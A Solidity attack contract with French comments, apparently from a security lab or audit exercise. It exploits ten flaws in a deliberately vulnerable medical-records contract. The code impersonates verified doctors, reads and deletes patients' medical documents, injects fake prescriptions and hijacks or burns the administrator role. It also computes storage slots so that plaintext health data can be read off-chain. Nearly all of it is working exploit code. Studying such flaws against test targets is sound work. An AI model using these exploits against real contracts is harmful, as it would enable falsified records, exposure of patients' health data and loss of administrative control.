// SPDX-License-Identifier: MIT
pragma solidity 0.8.20;

import {MedSecure} from "./MedSecure_vulnerable.sol";


/// @dev   
contract MedSecure_Attaquant {
    /// @notice Adresse du contrat MedSecure ciblé (vulnérable ou sécurisé).
    address public immutable cible;
    /// @notice true si la cible est MedSecure_Securise (certaines signatures diffèrent).
    bool public immutable cibleSecurisee;
    /// @notice Compte (EOA) qui pilote l'attaque.
    address public immutable operateur;

    /// @notice Journal de chaque attaque réussie (visible dans les traces forge test -vvvv).
    event AttaqueReussie(string faille, string detail);

    error NonOperateur();

    modifier seulementOperateur() {
        if (msg.sender != operateur) revert NonOperateur();
        _;
    }

    constructor(address _cible, bool _cibleSecurisee) {
        cible = _cible;
        cibleSecurisee = _cibleSecurisee;
        operateur = msg.sender;
    }


    /// @dev 
    function _appel(bytes memory data) internal returns (bytes memory) {
        (bool ok, bytes memory ret) = cible.call(data);
        if (!ok) {
            assembly {
                revert(add(ret, 32), mload(ret))
            }
        }
        return ret;
    }

    // =====================================================================
    //  F1 — Contrôle d'accès : enregistrement des acteurs (lignes 52-59)
    // =====================================================================

    /// @notice F1 (a) — L'attaquant s'auto-enregistre comme professionnel de santé.
    /// @dev    enregistrerActeur n'a aucun contrôle d'accès et force estVerifie = true :
    ///         le contrat d'attaque devient instantanément un « Médecin vérifié ».
    function attaqueF1_UsurperRole(string calldata faux_nom, uint8 role) external seulementOperateur {
        _appel(abi.encodeWithSignature("enregistrerActeur(address,string,uint8)", address(this), faux_nom, role));
        emit AttaqueReussie("F1", "Auto-enregistrement comme professionnel verifie");
    }

    /// @notice F1 (b) — L'attaquant écrase la fiche d'un VRAI médecin (nom, rôle, vérification).
    /// @dev    Le mapping acteurs[compte] est réécrit sans vérifier qu'il existe déjà.
    function attaqueF1_EcraserActeur(address victime, string calldata nouveau_nom, uint8 nouveau_role)
        external
        seulementOperateur
    {
        _appel(abi.encodeWithSignature("enregistrerActeur(address,string,uint8)", victime, nouveau_nom, nouveau_role));
        emit AttaqueReussie("F1", "Fiche d'un professionnel legitime ecrasee");
    }

    // =====================================================================
    //  F2 — Accès public aux documents (lignes 35 et 104-106)
    // =====================================================================

    /// @notice F2 (a) — Lecture de TOUS les documents médicaux d'un patient sans autorisation.
    /// @return nbDocuments    nombre de documents récupérés
    /// @return titre0         titre du premier document
    /// @return contenu0       contenu médical (en clair) du premier document
    function attaqueF2_LireDocuments(address patient)
        external
        seulementOperateur
        returns (uint256 nbDocuments, string memory titre0, string memory contenu0)
    {
        bytes memory ret = _appel(abi.encodeWithSignature("lireDocuments(address)", patient));
        if (!cibleSecurisee) {
            MedSecure.Document[] memory docs = abi.decode(ret, (MedSecure.Document[]));
            nbDocuments = docs.length;
            if (nbDocuments > 0) {
                titre0 = docs[0].titre;
                contenu0 = docs[0].contenu;
            }
            emit AttaqueReussie("F2", "Documents medicaux lus sans autorisation");
        }
    }

    /// @notice F2 (b) — Le getter automatique dossiers(address) (mapping public) divulgue
    ///         le nom du patient et son adresse propriétaire à n'importe qui.
    function attaqueF2_LireMetadonnees(address patient)
        external
        seulementOperateur
        returns (string memory nomPatient, address proprietaire)
    {
        bytes memory ret = _appel(abi.encodeWithSignature("dossiers(address)", patient));
        (nomPatient, proprietaire) = abi.decode(ret, (string, address));
        emit AttaqueReussie("F2", "Metadonnees du dossier lues via le getter public");
    }

    // =====================================================================
    //  F3 — Ajout non autorisé de documents (lignes 93-102)
    // =====================================================================

    /// @notice F3 — Injection d'un faux résultat / d'une fausse ordonnance dans le dossier
    ///         d'un patient, sans être professionnel, vérifié ni autorisé par le patient.
    function attaqueF3_InjecterFauxDocument(address patient, string calldata titre, string calldata contenu)
        external
        seulementOperateur
    {
        if (cibleSecurisee) {
            // Version sécurisée : ajouterDocument(patient, typeDocument, uriChiffre, hashContenu)
            _appel(
                abi.encodeWithSignature(
                    "ajouterDocument(address,uint8,string,bytes32)", patient, uint8(1), contenu, sha256(bytes(contenu))
                )
            );
        } else {
            _appel(abi.encodeWithSignature("ajouterDocument(address,string,string)", patient, titre, contenu));
        }
        emit AttaqueReussie("F3", "Faux document medical injecte");
    }
    // =====================================================================
    //  F4 — Suppression de documents (lignes 108-110)
    // =====================================================================

    /// @notice F4 — Effacement d'un document médical déjà déposé (preuve médicale détruite).
    /// @dev    delete remet l'élément à zéro mais laisse un « trou » : la longueur du tableau
    ///         ne change pas, le titre, le contenu et l'auteur deviennent vides.
    function attaqueF4_SupprimerDocument(address patient, uint256 index) external seulementOperateur {
        _appel(abi.encodeWithSignature("supprimerDocument(address,uint256)", patient, index));
        emit AttaqueReussie("F4", "Document medical efface");
    }

    // =====================================================================
    //  F5 — Suppression de dossiers (lignes 120-122)
    // =====================================================================

    /// @notice F5 — Effacement complet du dossier d'un patient (nom, propriétaire, documents,
    ///         liste d'autorisations). Le mapping accesAutorise n'est PAS effacé par delete.
    function attaqueF5_SupprimerDossier(address patient) external seulementOperateur {
        _appel(abi.encodeWithSignature("supprimerDossier(address)", patient));
        emit AttaqueReussie("F5", "Dossier patient efface");
    }

    // =====================================================================
    //  F6 — Modification des vérifications sans contrôle (lignes 61-63)
    // =====================================================================

    /// @notice F6 — Dé-vérifie un vrai médecin (déni de service) ou vérifie un complice.
    function attaqueF6_ModifierVerification(address compte, bool statut) external seulementOperateur {
        _appel(abi.encodeWithSignature("modifierVerification(address,bool)", compte, statut));
        emit AttaqueReussie("F6", "Statut de verification modifie");
    }
        // =====================================================================
    //  F7 — Prise de contrôle de l'administration (lignes 116-118)
    // =====================================================================

    /// @notice F7 (a) — L'attaquant se nomme administrateur du système.
    function attaqueF7_PrendreAdministration() external seulementOperateur {
        if (cibleSecurisee) {
            // Version sécurisée : transfert en deux étapes (proposer puis accepter)
            _appel(abi.encodeWithSignature("proposerAdministration(address)", address(this)));
            _appel(abi.encodeWithSignature("accepterAdministration()"));
        } else {
            _appel(abi.encodeWithSignature("transfererAdministration(address)", address(this)));
        }
        emit AttaqueReussie("F7", "Administration detournee");
    }

    /// @notice F7 (b) — Rend le système définitivement sans administrateur (address(0)).
    function attaqueF7_BruleAdministration() external seulementOperateur {
        if (cibleSecurisee) {
            _appel(abi.encodeWithSignature("proposerAdministration(address)", address(0)));
        } else {
            _appel(abi.encodeWithSignature("transfererAdministration(address)", address(0)));
        }
        emit AttaqueReussie("F7", "Administration envoyee vers address(0)");
    }

    // =====================================================================
    //  F8 — Données médicales stockées en clair on-chain (lignes 11, 25, 41, 93)
    // =====================================================================

    /// @notice F8 — Calcule l'emplacement de stockage EXACT du champ contenu d'un document.
    /// @dev    Cette attaque est HORS-CHAÎNE : il suffit d'appeler eth_getStorageAt(cible, slot)
    ///         sur n'importe quel nœud RPC (ou de décoder les calldata de la transaction
    ///         ajouterDocument). Même si lireDocuments était protégé, le contenu resterait
    ///         lisible. Disposition du stockage de MedSecure_vulnerable :
    ///           slot 0 = administrateur, slot 1 = acteurs, slot 2 = dossiers
    ///           base = keccak256(patient . 2)
    ///           base+0 nomPatient | base+1 proprietaire | base+2 documents.length
    ///           base+3 accesAutorise | base+4 listeAutorisations.length
    ///           documents[i] = keccak256(base+2) + 4*i  (titre, contenu, auteur, dateAjout)
    function calculerSlotContenu(address patient, uint256 index) public pure returns (bytes32) {
        uint256 base = uint256(keccak256(abi.encode(patient, uint256(2))));
        uint256 debutTableau = uint256(keccak256(abi.encode(base + 2)));
        return bytes32(debutTableau + 4 * index + 1);
    }

    /// @notice F8 — Slot du nom du patient (stocké en clair).
    function calculerSlotNomPatient(address patient) public pure returns (bytes32) {
        return keccak256(abi.encode(patient, uint256(2)));
    }

    /// @notice F5/F9 — Slot de accesAutorise[professionnel] (survit au delete du dossier).
    function calculerSlotAcces(address patient, address professionnel) public pure returns (bytes32) {
        uint256 base = uint256(keccak256(abi.encode(patient, uint256(2))));
        return keccak256(abi.encode(professionnel, base + 3));
    }

    /// @notice F9 — Slot de listeAutorisations.length.
    function calculerSlotLongueurAutorisations(address patient) public pure returns (bytes32) {
        uint256 base = uint256(keccak256(abi.encode(patient, uint256(2))));
        return bytes32(base + 4);
    }

    // =====================================================================
    //  F9 — Gestion incohérente des autorisations / absence d'historique
    //       (lignes 69-74, 76-81, 83-87, 104-106)
    // =====================================================================

    /// @notice F9 (a) — Accorde n fois l'accès à une adresse quelconque (non enregistrée,
    ///         non vérifiée) sans même posséder de dossier : aucune vérification, doublons
    ///         illimités dans listeAutorisations (croissance non bornée = gas griefing),
    ///         et des événements AccesAccorde trompeurs pour les indexeurs hors-chaîne.
    function attaqueF9_AutorisationsIncoherentes(address beneficiaire, uint256 n) external seulementOperateur {
        for (uint256 i = 0; i < n; i++) {
            _appel(abi.encodeWithSignature("accorderAcces(address)", beneficiaire));
        }
        emit AttaqueReussie("F9", "Autorisations dupliquees vers un acteur non verifie");
    }

    /// @notice F9 (b) — Consultation d'un dossier : aucune trace n'est conservée
    ///         (fonction view, aucun événement, aucune écriture en stockage).
    function attaqueF9_ConsultationSansTrace(address patient) external view returns (uint256 nbDocuments) {
        (bool ok, bytes memory ret) = cible.staticcall(abi.encodeWithSignature("lireDocuments(address)", patient));
        if (!ok) {
            assembly {
                revert(add(ret, 32), mload(ret))
            }
        }
        if (!cibleSecurisee) {
            nbDocuments = abi.decode(ret, (MedSecure.Document[])).length;
        }
    }

    // =====================================================================
    //  F10 — Validation des entrées absente
    // =====================================================================

    /// @notice F10 — Enregistre address(0) avec un nom vide et le rôle « Aucun » : accepté.
    function attaqueF10_EntreesInvalides() external seulementOperateur {
        _appel(abi.encodeWithSignature("enregistrerActeur(address,string,uint8)", address(0), "", uint8(0)));
        emit AttaqueReussie("F10", "Entrees invalides acceptees");
    }
}

